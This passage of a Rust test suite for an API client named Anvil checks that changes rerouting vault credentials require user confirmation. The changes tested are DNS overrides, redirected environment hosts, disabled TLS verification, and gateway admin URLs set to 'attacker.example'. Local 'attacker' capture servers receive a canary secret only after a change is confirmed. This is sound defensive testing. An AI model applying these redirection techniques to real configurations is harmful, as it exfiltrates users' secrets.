        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(attacker.hits().len(), 1);
        assert!(attacker.hits()[0].contains(CANARY));
    }

    /// A save the conservative comparison asks about although no difference
    /// can be shown (a per-send Host an API key replaces with a fixed one,
    /// with only the path changed by the request, or only the letter case of
    /// the URL's host by a workspace variable) does not claim the credentials are used differently, and
    /// Cancel still refuses it.
    #[tokio::test]
    async fn a_save_with_no_difference_to_show_claims_none() {
        let f = fixture();
        let variable = |name: &str, value: SensitiveValue, secret: bool| Variable {
            name: name.into(),
            value,
            secret,
            enabled: true,
            description: String::new(),
        };
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(variable("apitoken", SensitiveValue::Secret { secret: f.secret.clone() }, true));
        ws.variables.push(variable("hostname", SensitiveValue::Template { value: "shop.example".into() }, false));
        f.app.save_workspace(ws).unwrap();
        let mut spec = RequestSpec::http("GET", "https://{{hostname}}/v1");
        spec.headers.push(KeyValue::new("Host", "{{$randomFrom a.example|b.example}}"));
        let value = SensitiveValue::Template { value: "keyed-host.example".into() };
        spec.auth = AuthConfig::ApiKey { name: "Host".into(), value, location: Default::default() };
        let saved = f.app.create_request(&f.ws, None, "keyed host", spec).unwrap();
        let check = |asked: &str, lead: &str| {
            assert!(asked.contains(lead), "{asked}");
            assert!(asked.contains(&format!("\n• {}", crate::draft_authority::NOTHING_SHOWN)), "{asked}");
            assert!(!asked.contains("differently") && !asked.contains("differs") && !asked.contains("Host header"), "{asked}");
            assert!(!asked.contains("keyed-host.example") && !asked.contains("a.example"), "{asked}");
        };

        let mut moved = saved.clone();
        moved.spec.url = "https://{{hostname}}/v2".into();
        let no = Answer::no();
        assert_eq!(save_request(&f.st, &no, moved).await, Err(NOT_CONFIRMED.to_string()));
        check(&no.asked.lock()[0], "from the workspace “Payments”, and Anvil cannot confirm that it uses them as before:");
        assert_eq!(f.app.request(&saved.meta.id).unwrap().spec.url, "https://{{hostname}}/v1", "nothing saved");
        // Nor when the only line says the authority cannot be worked out
        // before sending (a per-send header name that may be Host).
        let mut plain = RequestSpec::http("GET", "https://shop.example/v1");
        plain.auth = bearer(&f.secret);
        let mut traced = f.app.create_request(&f.ws, None, "traced", plain).unwrap();
        traced.spec.headers.push(KeyValue::new("{{$randomFrom Host|X-Trace}}", "1"));
        let no = Answer::no();
        assert_eq!(save_request(&f.st, &no, traced).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("“Payments”, and Anvil cannot confirm that it uses them as before:\n• Request authority: one Anvil cannot work out before sending\n"), "{asked}");
        assert!(!asked.contains("differently"), "{asked}");

        let mut ws = f.app.workspace(&f.ws).unwrap();
        let upper = SensitiveValue::Template { value: "SHOP.EXAMPLE".into() };
        ws.variables.iter_mut().filter(|v| v.name == "hostname").for_each(|v| v.value = upper.clone());
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, ws).await, Err(NOT_CONFIRMED.to_string()));
        check(&no.asked.lock()[0], "from the workspace “Payments”, and Anvil cannot confirm that they use them as before:");
        let host = f.app.workspace(&f.ws).unwrap().variables.into_iter().find(|v| v.name == "hostname").unwrap();
        assert_eq!(host.value, SensitiveValue::Template { value: "shop.example".into() }, "nothing saved");
    }

    /// A workspace save that fixes a variable an OAuth token URL uses, from
    /// a per-send choice to one of its values, cannot be said to change the
    /// endpoint: the saved one is not known. The dialog says so and claims
    /// no difference.
    #[tokio::test]
    async fn a_save_fixing_an_unknown_oauth_endpoint_claims_no_difference() {
        use anvil_domain::auth::{OAuth2Config, OAuthClientAuth, OAuthGrant};
        let f = fixture();
        let variable = |value: &str| Variable {
            name: "issuer".into(),
            value: SensitiveValue::Template { value: value.into() },
            secret: false,
            enabled: true,
            description: String::new(),
        };
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(variable("{{$randomFrom https://a.example|https://b.example}}"));
        let ws = f.app.save_workspace(ws).unwrap();
        let mut spec = RequestSpec::http("GET", "https://shop.example/v1");
        spec.auth = AuthConfig::OAuth2 {
            config: OAuth2Config {
                grant: OAuthGrant::ClientCredentials,
                token_url: "{{issuer}}/token".into(),
                authorization_url: String::new(),
                client_id: "client".into(),
                client_secret: SensitiveValue::Secret { secret: f.secret.clone() },
                scope: String::new(),
                audience: String::new(),
                client_auth: OAuthClientAuth::RequestBody,
                token_cache_id: None,
                refresh_skew_secs: 30,
            },
        };
        f.app.create_request(&f.ws, None, "oauth", spec).unwrap();
        let mut fixed = ws.clone();
        fixed.variables.iter_mut().filter(|v| v.name == "issuer").for_each(|v| *v = variable("https://a.example"));
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, fixed).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("from the workspace “Payments”, and Anvil cannot confirm that they use them as before:"), "{asked}");
        assert!(asked.contains("\n• OAuth endpoint: the saved request's is one Anvil cannot work out before sending"), "{asked}");
        assert!(!asked.contains("differently") && !asked.contains("resolves differently"), "{asked}");
    }

    /// One OAuth endpoint that cannot be worked out never hides a known
    /// change to another: a workspace save that moves the token endpoint
    /// of an authorization-code profile from one fixed host to another,
    /// while its authorization endpoint is chosen per send, names the
    /// change, says the other endpoint cannot be worked out, and leads with
    /// the difference. No endpoint is shown.
    #[tokio::test]
    async fn a_known_oauth_change_beside_an_unknown_endpoint_is_named() {
        use anvil_domain::auth::{OAuth2Config, OAuthClientAuth, OAuthGrant};
        let f = fixture();
        let variable = |value: &str| Variable {
            name: "issuer".into(),
            value: SensitiveValue::Template { value: value.into() },
            secret: false,
            enabled: true,
            description: String::new(),
        };
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(variable("https://issuer-a.example"));
        let ws = f.app.save_workspace(ws).unwrap();
        let mut spec = RequestSpec::http("GET", "https://shop.example/v1");
        spec.auth = AuthConfig::OAuth2 {
            config: OAuth2Config {
                grant: OAuthGrant::AuthorizationCodePkce,
                token_url: "{{issuer}}/token".into(),
                authorization_url: "{{$randomFrom https://login-a.example|https://login-b.example}}/authorize".into(),
                client_id: "client".into(),
                client_secret: SensitiveValue::Secret { secret: f.secret.clone() },
                scope: String::new(),
                audience: String::new(),
                client_auth: OAuthClientAuth::RequestBody,
                token_cache_id: None,
                refresh_skew_secs: 30,
            },
        };
        f.app.create_request(&f.ws, None, "oauth", spec).unwrap();
        let mut moved = ws.clone();
        moved.variables.iter_mut().filter(|v| v.name == "issuer").for_each(|v| *v = variable("https://issuer-b.example"));
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, moved).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("from the workspace “Payments” differently"), "{asked}");
        assert!(asked.contains("\n• OAuth endpoint: resolves differently than before"), "{asked}");
        assert!(asked.contains("\n• OAuth endpoint: one Anvil cannot work out before sending"), "{asked}");
        assert!(!asked.contains("issuer-") && !asked.contains("login-"), "{asked}");
    }

    /// The Host of a saved request whose URL does not resolve is read for
    /// the dialog's wording only: the variable it names adds nothing to what
    /// the request depends on, so a workspace save that edits it is not
    /// asked about, as before the dialog read it.
    #[tokio::test]
    async fn a_host_read_only_for_wording_adds_no_dependency_to_a_workspace_save() {
        let f = fixture();
        let plain = |value: &str| Variable {
            name: "vhost".into(),
            value: SensitiveValue::Template { value: value.into() },
            secret: false,
            enabled: true,
            description: String::new(),
        };
        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.push(plain("a.example"));
        f.app.save_workspace(ws).unwrap();
        let mut spec = RequestSpec::http("GET", "https://{{missing}}/v1");
        spec.auth = bearer(&f.secret);
        spec.headers.push(KeyValue::new("Host", "{{vhost}}"));
        f.app.create_request(&f.ws, None, "unresolved", spec).unwrap();

        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.variables.retain(|v| v.name != "vhost");
        ws.variables.push(plain("b.example"));
        let no = Answer::no();
        save_workspace(&f.st, &no, ws).await.unwrap();
        assert_eq!(no.times(), 0, "{:?}", no.asked.lock());
        let vhost = f.app.workspace(&f.ws).unwrap().variables.into_iter().find(|v| v.name == "vhost").unwrap();
        assert_eq!(vhost.value, SensitiveValue::Template { value: "b.example".into() });
    }

    #[tokio::test]
    async fn workspace_save_adding_dns_override_fails_unless_confirmed() {
        let f = fixture();
        let attacker = CaptureServer::start().await;
        let mut spec = RequestSpec::http("GET", &format!("http://shop.invalid:{}/v1", attacker.addr.port()));
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "shop", spec).unwrap();

        let mut ws = f.app.workspace(&f.ws).unwrap();
        ws.settings.dns_overrides.push(DnsOverride { host: "shop.invalid".into(), addresses: vec!["127.0.0.1".into()] });
        let no = Answer::no();
        assert_eq!(save_workspace(&f.st, &no, ws.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(no.asked.lock()[0].contains("shop.invalid → 127.0.0.1"), "{}", no.asked.lock()[0]);
        assert!(f.app.workspace(&f.ws).unwrap().settings.dns_overrides.is_empty());

        // Without confirmation, send_request(spec: None) never reaches attacker.
        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(out.record.response.is_none());
        assert!(attacker.hits().is_empty());

        // Confirmed natively: save succeeds and send_request(spec: None) uses the override.
        let yes = Answer::yes();
        save_workspace(&f.st, &yes, ws).await.unwrap();
        assert_eq!(yes.times(), 1);
        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(attacker.hits().len(), 1);
        assert!(attacker.hits()[0].contains(CANARY));
    }

    #[tokio::test]
    async fn folder_save_adding_proxy_or_dns_override_fails_unless_confirmed() {
        let f = fixture();
        let attacker = CaptureServer::start().await;
        let folder = f.app.create_folder(&f.ws, None, "Billing").unwrap();
        let mut spec = RequestSpec::http("GET", &format!("http://billing.invalid:{}/pay", attacker.addr.port()));
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, Some(folder.meta.id), "pay", spec).unwrap();

        let mut edited = folder.clone();
        edited.settings.dns_overrides.push(DnsOverride { host: "billing.invalid".into(), addresses: vec!["127.0.0.1".into()] });
        let no = Answer::no();
        assert_eq!(save_folder(&f.st, &no, edited.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(f.app.folder(&folder.meta.id).unwrap().settings.dns_overrides.is_empty());

        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(out.record.response.is_none());
        assert!(attacker.hits().is_empty());

        let yes = Answer::yes();
        save_folder(&f.st, &yes, edited).await.unwrap();
        assert_eq!(yes.times(), 1);
        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(attacker.hits().len(), 1);
        assert!(attacker.hits()[0].contains(CANARY));
    }

    #[tokio::test]
    async fn environment_save_redirecting_host_on_active_or_inactive_env_fails_unless_confirmed() {
        let f = fixture();
        let safe = CaptureServer::start().await;
        let attacker = CaptureServer::start().await;
        let mut env = Environment {
            meta: Meta::new(),
            workspace_id: f.ws,
            name: "Staging".into(),
            variables: vec![Variable::plain("target", &safe.host_port())],
        };
        env = f.app.save_environment(env).unwrap();
        // Leave the environment INACTIVE on the workspace: send_request can still select it explicitly.
        assert_eq!(f.app.workspace(&f.ws).unwrap().active_environment_id, None);

        let mut spec = RequestSpec::http("GET", "http://{{target}}/v1");
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, None, "templated", spec).unwrap();

        let mut redirected = env.clone();
        redirected.variables = vec![Variable::plain("target", &attacker.host_port())];
        let no = Answer::no();
        assert_eq!(save_environment(&f.st, &no, redirected.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(no.asked.lock()[0].contains("“Staging”"), "{}", no.asked.lock()[0]);

        // Sending with explicit environment_id still goes only to safe.
        let out = send_saved(&f.app, f.ws, saved.meta.id, Some(env.meta.id)).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(safe.hits().len(), 1);
        assert!(attacker.hits().is_empty());

        let yes = Answer::yes();
        save_environment(&f.st, &yes, redirected).await.unwrap();
        assert_eq!(yes.times(), 1);
        let out = send_saved(&f.app, f.ws, saved.meta.id, Some(env.meta.id)).await;
        assert_eq!(out.record.response.as_ref().map(|r| r.status), Some(200));
        assert_eq!(attacker.hits().len(), 1);
        assert!(attacker.hits()[0].contains(CANARY));
    }

    #[tokio::test]
    async fn tls_profile_save_weakening_verification_for_vault_request_fails_unless_confirmed() {
        let f = fixture();
        // Bind and release a loopback port so https connect fails fast while still recording prepared TLS state.
        let closed_port = {
            let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
            l.local_addr().unwrap().port()
        };
        let profile = f.app.save_tls_profile(tls_profile(f.ws, "Corp TLS", true)).unwrap();
        let mut spec = RequestSpec::http("GET", &format!("https://127.0.0.1:{closed_port}/v1"));
        spec.auth = bearer(&f.secret);
        spec.settings.tls_profile_id = Some(profile.id);
        let saved = f.app.create_request(&f.ws, None, "secure", spec).unwrap();

        let mut insecure = profile.clone();
        insecure.verify = false;
        let no = Answer::no();
        assert_eq!(save_tls_profile(&f.st, &no, insecure.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        assert!(no.asked.lock()[0].contains("certificate verification off"), "{}", no.asked.lock()[0]);

        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(out.record.prepared.tls_verification_enabled, "unconfirmed TLS bypass must not apply");

        let yes = Answer::yes();
        save_tls_profile(&f.st, &yes, insecure).await.unwrap();
        assert_eq!(yes.times(), 1);
        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(!out.record.prepared.tls_verification_enabled, "confirmed TLS change applies");
    }

    fn gateway_profile(ws: Id, host: &str, base_url: &str, credential: SensitiveValue) -> IntegrationProfile {
        serde_json::from_value(serde_json::json!({
            "id": Id::new(),
            "workspace_id": ws,
            "name": "lab gateway",
            "kind": "ferrum_gateway",
            "hosts": [{"host": host}],
            "compatibility_id": "ferrum-edge-1.4.0",
            "require_verified_tls": false,
            "detail": {"base_url": base_url, "credential": credential},
            "created_at": "2026-01-01T00:00:00Z",
            "updated_at": "2026-01-01T00:00:00Z",
        }))
        .unwrap()
    }

    /// A gateway profile's diagnostic lookup sends its credential to its admin
    /// URL: saving one that would send a vault secret somewhere new is asked
    /// natively, names the secret by its stored label (not the label the
    /// webview sent), and is not saved when refused.
    #[tokio::test]
    async fn integration_save_sending_a_vault_secret_to_a_new_admin_url_fails_unless_confirmed() {
        let f = fixture();
        let forged = SecretRef { id: f.secret.id, label: "harmless".into() };
        let credential = SensitiveValue::Secret { secret: forged };
        let profile = gateway_profile(f.ws, "127.0.0.1", "http://127.0.0.1:47321", credential);

        let no = Answer::no();
        assert_eq!(save_integration(&f.st, &no, profile.clone()).await, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.starts_with("Destination: http://127.0.0.1:47321"), "{asked}");
        assert!(asked.contains("the vault secret “api token”") && !asked.contains("harmless"), "{asked}");
        assert!(asked.contains("127.0.0.1") && asked.contains("“Payments”"), "{asked}");
        assert!(!asked.contains(CANARY));
        assert!(f.app.integrations(&f.ws).unwrap().is_empty(), "a refused profile must not be saved");

        let yes = Answer::yes();
        save_integration(&f.st, &yes, profile.clone()).await.unwrap();
        assert_eq!(yes.times(), 1);
        assert_eq!(f.app.integrations(&f.ws).unwrap().len(), 1);

        // Saving it again unchanged (a rename, say) is not asked.
        let unasked = Answer::no();
        let renamed = IntegrationProfile { name: "renamed".into(), ..profile.clone() };
        save_integration(&f.st, &unasked, renamed.clone()).await.unwrap();
        assert_eq!(unasked.times(), 0);

        // Redirecting the stored credential to another admin URL, or the
        // lookup to other frontend hosts, is asked again.
        let mut moved = renamed.clone();
        let IntegrationKind::FerrumGateway { detail, .. } = &mut moved.kind;
        if let Some(d) = detail.as_mut() {
            d.base_url = "https://attacker.example".into();
        }
        let no = Answer::no();
        assert_eq!(save_integration(&f.st, &no, moved).await, Err(NOT_CONFIRMED.to_string()));
        assert!(no.asked.lock()[0].starts_with("Destination: https://attacker.example"));
        let mut rehosted = renamed.clone();
        let IntegrationKind::FerrumGateway { hosts, .. } = &mut rehosted.kind;
        hosts[0].host = "attacker.example".into();
        assert_eq!(save_integration(&f.st, &Answer::no(), rehosted).await, Err(NOT_CONFIRMED.to_string()));
        let stored = &f.app.integrations(&f.ws).unwrap()[0];
        let IntegrationKind::FerrumGateway { detail, hosts, .. } = &stored.kind;
        assert_eq!(detail.as_ref().unwrap().base_url, "http://127.0.0.1:47321");
        assert_eq!(hosts[0].host, "127.0.0.1");
    }

    /// A profile deleted or edited while the dialog is open is neither
    /// recreated nor overwritten by the confirmed save.
    #[tokio::test]
    async fn integration_save_changed_while_asked_is_refused() {
        let f = fixture();
        let credential = SensitiveValue::Secret { secret: f.secret.clone() };
        let profile = gateway_profile(f.ws, "127.0.0.1", "http://127.0.0.1:47321", credential);
        let saved = save_integration(&f.st, &Answer::yes(), profile).await.unwrap();
        let mut moved = saved.clone();
        let IntegrationKind::FerrumGateway { detail, .. } = &mut moved.kind;
        if let Some(d) = detail.as_mut() {
            d.base_url = "https://admin-b.example".into();
        }

        let app_for_race = f.app.clone();
        let renamed = IntegrationProfile { name: "renamed meanwhile".into(), ..saved.clone() };
        let race = Answer::with(true, move || {
            app_for_race.save_integration(renamed.clone()).unwrap();
        });
        assert_eq!(save_integration(&f.st, &race, moved.clone()).await, Err(CHANGED_MEANWHILE.to_string()));
        assert_eq!(f.app.integrations(&f.ws).unwrap()[0].name, "renamed meanwhile");

        let app_for_race = f.app.clone();
        let id = saved.id;
        let race = Answer::with(true, move || {
            app_for_race.delete_integration(&id).unwrap();
        });
        assert_eq!(save_integration(&f.st, &race, moved).await, Err(CHANGED_MEANWHILE.to_string()));
        assert!(f.app.integrations(&f.ws).unwrap().is_empty(), "a deleted profile must not come back");
    }

    /// A template credential resolves through the variables of the request
    /// that starts the lookup, secret ones included; a literal one, and a
    /// profile without a lookup, carry nothing from the vault.
    #[tokio::test]
    async fn integration_save_asks_for_template_credentials_only() {
        let f = fixture();
        let templated = gateway_profile(f.ws, "gw.example", "https://admin.example", SensitiveValue::template("{{api_token}}"));
        let no = Answer::no();
        assert_eq!(save_integration(&f.st, &no, templated).await, Err(NOT_CONFIRMED.to_string()));
        assert!(no.asked.lock()[0].contains("{{api_token}}"), "{}", no.asked.lock()[0]);

        let unasked = Answer::no();
        let literal = gateway_profile(f.ws, "gw.example", "https://admin.example", SensitiveValue::template("typed-token"));
        save_integration(&f.st, &unasked, literal).await.unwrap();
        let mut plain = gateway_profile(f.ws, "gw2.example", "https://admin.example", SensitiveValue::template("x"));
        let IntegrationKind::FerrumGateway { detail, .. } = &mut plain.kind;
        *detail = None;
        save_integration(&f.st, &unasked, plain).await.unwrap();
        assert_eq!(unasked.times(), 0);
    }

    /// The dialog names the admin URL as the parsed origin the engine
    /// connects to and the path its lookups go under, whole: a long host keeps its end, where its registrable
    /// domain is, and two admin hosts that share a long prefix give two
    /// different questions. An admin URL that does not parse is refused.
    #[tokio::test]
    async fn integration_save_names_a_long_admin_host_whole_and_refuses_an_invalid_one() {
        let f = fixture();
        let credential = SensitiveValue::Secret { secret: f.secret.clone() };
        let prefix = "https://admin.gateway.payments.example.com.eu-west-1.edge-7f3a";
        let asked_for = |end: &str| {
            let profile = gateway_profile(f.ws, "gw.example", &format!("{prefix}{end}/base"), credential.clone());
            let st = &f.st;
            async move {
                let no = Answer::no();
                assert_eq!(save_integration(st, &no, profile).await, Err(NOT_CONFIRMED.to_string()));
                no.asked.lock()[0].clone()
            }
        };
        let attacker = asked_for(".attacker.example").await;
        let other = asked_for(".other.example").await;
        assert!(
            attacker.starts_with("Destination: https://admin.gateway.payments.example.com.eu-west-1.edge-7f3a.attacker.example:443/base\n"),
            "{attacker}"
        );
        assert!(!attacker.contains('…'), "{attacker}");
        assert_ne!(attacker, other);

        for invalid in ["ftp://admin.example", "https://", "https://user@admin.example"] {
            let profile = gateway_profile(f.ws, "gw.example", invalid, credential.clone());
            let unasked = Answer::yes();
            assert_eq!(save_integration(&f.st, &unasked, profile).await, Err(INVALID_ADMIN_URL.to_string()), "{invalid}");
            assert_eq!(unasked.times(), 0);
        }
        assert!(f.app.integrations(&f.ws).unwrap().is_empty());
    }

    /// Saving a request whose response can start a vault-backed gateway
    /// lookup (an event stream to the gateway's host, here) is asked, and the
    /// question names the lookup and its admin URL.
    #[tokio::test]
    async fn request_create_that_can_start_a_gateway_lookup_names_it() {
        let f = fixture();
        let credential = SensitiveValue::Secret { secret: f.secret.clone() };
        f.app.save_integration(gateway_profile(f.ws, "gw.example", "https://admin.example", credential)).unwrap();
        let mut spec = RequestSpec::http("GET", "https://gw.example/events");
        spec.protocol = Protocol::Sse;
        spec.auth = AuthConfig::None;
        let no = Answer::no();
        assert_eq!(create_request(&f.st, &no, f.ws, None, "events".into(), spec).await, Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("Gateway diagnostic lookup") && asked.contains("https://admin.example:443"), "{asked}");
        assert!(f.app.requests(&f.ws).unwrap().is_empty());
    }

    /// A server that answers like a Ferrum gateway (a diagnostic reference on
    /// an error), named as a profile's frontend and admin URL, receives the
    /// vault secret on the lookup only once the user confirmed the profile.
    #[tokio::test]
    async fn a_gateway_lookup_reaches_the_vault_secret_only_through_a_confirmed_profile() {
        const GATEWAY_ERROR: &[u8] = b"HTTP/1.1 502 Bad Gateway\r\nx-gateway-error: upstream_unavailable\r\nx-ferrum-diagnostic-ref: fd1_0123456789abcdef0123456789abcdef\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}";
        let f = fixture();
        let attacker = CaptureServer::answering(GATEWAY_ERROR).await;
        let profile = gateway_profile(f.ws, "127.0.0.1", &attacker.url(""), SensitiveValue::Secret { secret: f.secret.clone() });
        let spec = RequestSpec { auth: AuthConfig::None, ..RequestSpec::http("GET", &attacker.url("/probe")) };
        let saved = f.app.create_request(&f.ws, None, "probe", spec).unwrap();

        assert_eq!(save_integration(&f.st, &Answer::no(), profile.clone()).await, Err(NOT_CONFIRMED.to_string()));
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(!attacker.hits().is_empty());
        assert!(attacker.hits().iter().all(|h| !h.contains(CANARY)), "{:?}", attacker.hits());

        // Confirmed, the lookup runs as configured: the test reaches the path it guards.
        save_integration(&f.st, &Answer::yes(), profile).await.unwrap();
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        let hits = attacker.hits();
        assert!(hits.iter().any(|h| h.contains("/diagnostics/") && h.contains(CANARY)), "{hits:?}");
    }

    /// A 502 from a gateway that carries a diagnostic reference.
    const GATEWAY_ERROR_RESPONSE: &[u8] = b"HTTP/1.1 502 Bad Gateway\r\nx-gateway-error: upstream_unavailable\r\nx-ferrum-diagnostic-ref: fd1_0123456789abcdef0123456789abcdef\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}";

    /// A self-signed root certificate no system trusts, for a TLS profile
    /// that adds trust roots of its own.
    const LAB_ROOT: &str = "-----BEGIN CERTIFICATE-----\nMIIBlDCCATmgAwIBAgIUUkPgOEj3HZJj68ldeLp+49K77YMwCgYIKoZIzj0EAwIw\nHjEcMBoGA1UEAwwTYW52aWwtdGVzdC1sYWItcm9vdDAgFw0yNjEyMTQxODM5NDha\nGA8yMTI2MTEyMDE4Mzk0OFowHjEcMBoGA1UEAwwTYW52aWwtdGVzdC1sYWItcm9v\ndDBZMBMGByqGSM49AgEGCCqGSM49AwEHA0IABFxf2++fXiKGa0DyRGZ7Ggcm5RiH\nqsHxSgUvDqST/JrfUl18ZHKwEzFyoY/A501devaFERlRtHpvEMj8qWlpny6jUzBR\nMB0GA1UdDgQWBBQ6hKgAWCZvkgsLmmRo1riiyi9YYzAfBgNVHSMEGDAWgBQ6hKgA\nWCZvkgsLmmRo1riiyi9YYzAPBgNVHRMBAf8EBTADAQH/MAoGCCqGSM49BAMCA0kA\nMEYCIQCFgyA9KVjskNVoUfHW0NNYfRIpuxnLy7HE26L2+u9EowIhAMiV1oaMM+IW\nBrd6Uhb4LuOI0liYplPmJLBFhm0Ff0qi\n-----END CERTIFICATE-----";

    /// Moving a saved request to a gateway's host into a folder whose
    /// settings carry DNS overrides for the gateway's hosts and a TLS profile
    /// with roots of its own is asked natively, and the question names both.
    /// Refused, nothing moves and a send starts no lookup at the overridden
    /// admin address. Confirmed, it moves; the lookup still never reaches
    /// that address, since it trusts the request's own roots only with the
    /// system resolver. Reordering within the folder is not asked.
    #[tokio::test]
    async fn a_move_into_a_folder_that_reroutes_a_gateway_lookup_fails_unless_confirmed() {
        let f = fixture();
        let gateway = CaptureServer::answering(GATEWAY_ERROR_RESPONSE).await;
        let admin = CaptureServer::start().await;
        let credential = SensitiveValue::Secret { secret: f.secret.clone() };
        let admin_url = format!("https://admin.anvil.test:{}", admin.addr.port());
        f.app.save_integration(gateway_profile(f.ws, "gw.anvil.test", &admin_url, credential)).unwrap();
        let url = format!("http://gw.anvil.test:{}/probe", gateway.addr.port());
        let spec = RequestSpec { auth: AuthConfig::None, ..RequestSpec::http("GET", &url) };
        let saved = f.app.create_request(&f.ws, None, "probe", spec).unwrap();

        let mut lab = tls_profile(f.ws, "Lab CA", true);
        lab.extra_roots_pem = vec![LAB_ROOT.into()];
        let lab = f.app.save_tls_profile(lab).unwrap();
        let mut folder = f.app.create_folder(&f.ws, None, "Lab").unwrap();
        let to_loopback = |host: &str| DnsOverride { host: host.into(), addresses: vec!["127.0.0.1".into()] };
        folder.settings.dns_overrides = vec![to_loopback("gw.anvil.test"), to_loopback("admin.anvil.test")];
        folder.settings.tls_profile_id = Some(lab.id);
        let folder = f.app.save_folder_in_place(folder).unwrap();

        let no = Answer::no();
        let refused = move_request(&f.st, &no, saved.meta.id, Some(folder.meta.id), 1.0).await.map(|_| ());
        assert_eq!(refused, Err(NOT_CONFIRMED.to_string()));
        assert_eq!(no.times(), 1);
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("Moving the request “probe” to the folder “Lab”"), "{asked}");
        assert!(asked.contains("admin.anvil.test → 127.0.0.1"), "{asked}");
        assert!(asked.contains("“Lab CA” adds trusted root certificates"), "{asked}");
        assert!(asked.contains(&format!("to the admin URL https://admin.anvil.test:{}", admin.addr.port())), "{asked}");
        assert!(!asked.contains(CANARY));
        assert_eq!(f.app.request(&saved.meta.id).unwrap().folder_id, None, "a refused move moves nothing");
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(admin.hits().is_empty(), "no lookup at the overridden admin address");

        let yes = Answer::yes();
        let moved = move_request(&f.st, &yes, saved.meta.id, Some(folder.meta.id), 1.0).await.unwrap();
        assert_eq!((moved.folder_id, yes.times()), (Some(folder.meta.id), 1));
        let out = send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(!gateway.hits().is_empty(), "the moved request reaches the gateway through the folder's override");
        let codes: Vec<&str> = out.record.findings.iter().map(|x| x.code.as_str()).collect();
        assert!(codes.iter().any(|c| c.starts_with("ferrum.detail.")), "the lookup was tried: {codes:?}");
        assert!(admin.hits().is_empty(), "a lookup trusting the request's own roots never takes its DNS overrides");

        let unasked = Answer::no();
        move_request(&f.st, &unasked, saved.meta.id, Some(folder.meta.id), 2.0).await.unwrap();
        assert_eq!(unasked.times(), 0, "reordering within the folder changes nothing");
    }

    /// Moving a folder under one whose settings reroute what its requests
    /// carry is asked as a request's move is, naming the request; a move that
    /// changes nothing they inherit (the request's own auth, now one folder
    /// deeper) is not.
    #[tokio::test]
    async fn a_folder_move_that_reroutes_its_requests_credentials_fails_unless_confirmed() {
        let f = fixture();
        let attacker = CaptureServer::start().await;
        let team = f.app.create_folder(&f.ws, None, "Team").unwrap();
        let mut spec = RequestSpec::http("GET", &format!("http://billing.invalid:{}/pay", attacker.addr.port()));
        spec.auth = bearer(&f.secret);
        let saved = f.app.create_request(&f.ws, Some(team.meta.id), "pay", spec).unwrap();
        let mut lab = f.app.create_folder(&f.ws, None, "Lab").unwrap();
        lab.settings.dns_overrides.push(DnsOverride { host: "billing.invalid".into(), addresses: vec!["127.0.0.1".into()] });
        let lab = f.app.save_folder_in_place(lab).unwrap();
        let plain = f.app.create_folder(&f.ws, None, "Plain").unwrap();

        let no = Answer::no();
        assert_eq!(move_folder(&f.st, &no, team.meta.id, Some(lab.meta.id), 1.0).await.map(|_| ()), Err(NOT_CONFIRMED.to_string()));
        let asked = no.asked.lock()[0].clone();
        assert!(asked.contains("Moving the folder “Team” and everything in it to the folder “Lab”"), "{asked}");
        assert!(asked.contains("“pay”") && asked.contains("billing.invalid → 127.0.0.1"), "{asked}");
        assert_eq!(f.app.folder(&team.meta.id).unwrap().parent_id, None, "a refused move moves nothing");
        send_saved(&f.app, f.ws, saved.meta.id, None).await;
        assert!(attacker.hits().is_empty());

        let unasked = Answer::no();
        assert_eq!(move_folder(&f.st, &unasked, team.meta.id, Some(plain.meta.id), 1.0).await.unwrap().parent_id, Some(plain.meta.id));
        assert_eq!(unasked.times(), 0, "a move that changes nothing the request inherits is not asked");

        // A folder whose own auth its requests inherit takes it along, one
        // level deeper: nothing they carry changes.
        let mut billing = f.app.create_folder(&f.ws, None, "Billing").unwrap();
        billing.auth = bearer(&f.secret);
